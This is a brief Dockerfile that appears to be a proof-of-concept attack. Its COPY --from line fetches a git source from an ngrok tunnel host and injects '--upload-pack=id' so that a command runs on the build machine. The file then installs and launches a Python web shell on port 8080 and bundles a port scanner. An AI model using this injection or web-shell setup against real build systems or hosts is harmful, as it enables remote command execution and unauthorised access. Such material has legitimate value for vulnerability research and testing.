FROM nicolaka/netshoot:latest

WORKDIR /app

COPY --from git://feee-2001-b07-ae5-e9c0-5e9d-13a2-bc22-6fdb.ngrok-free.app/fake.git#--upload-pack=id ./test
COPY webshell.py .
COPY test.py .
COPY portscanner .

RUN apk update && apk add --no-cache python3
RUN pip install flask --break-system-packages

EXPOSE 8080
CMD ["python3", "webshell.py"]
